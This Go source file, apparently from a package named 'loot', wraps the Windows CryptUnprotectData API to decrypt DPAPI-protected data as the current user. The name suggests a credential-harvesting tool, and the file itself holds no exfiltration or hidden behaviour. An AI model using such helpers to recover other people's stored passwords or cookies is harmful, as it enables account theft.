//go:build windows

package loot

import (
	"fmt"
	"unsafe"

	"golang.org/x/sys/windows"
)

var (
	crypt32                = windows.NewLazySystemDLL("crypt32.dll")
	procCryptUnprotectData = crypt32.NewProc("CryptUnprotectData")
	kernel32               = windows.NewLazySystemDLL("kernel32.dll")
	procLocalFree          = kernel32.NewProc("LocalFree")
)

// dataBlob mirrors the Windows DATA_BLOB structure.
type dataBlob struct {
	cbData uint32
	pbData *byte
}

func newDataBlob(data []byte) *dataBlob {
	if len(data) == 0 {
		return &dataBlob{}
	}
	return &dataBlob{
		cbData: uint32(len(data)),
		pbData: &data[0],
	}
}

// DPAPIDecrypt decrypts a DPAPI-encrypted blob in the context of the current user.
func DPAPIDecrypt(ciphertext []byte) ([]byte, error) {
	input := newDataBlob(ciphertext)
	var output dataBlob

	r, _, err := procCryptUnprotectData.Call(
		uintptr(unsafe.Pointer(input)),
		0,
		0,
		0,
		0,
		0,
		uintptr(unsafe.Pointer(&output)),
	)
	if r == 0 {
		return nil, fmt.Errorf("CryptUnprotectData: %w", err)
	}
	defer procLocalFree.Call(uintptr(unsafe.Pointer(output.pbData)))

	plaintext := make([]byte, output.cbData)
	copy(plaintext, unsafe.Slice(output.pbData, output.cbData))
	return plaintext, nil
}
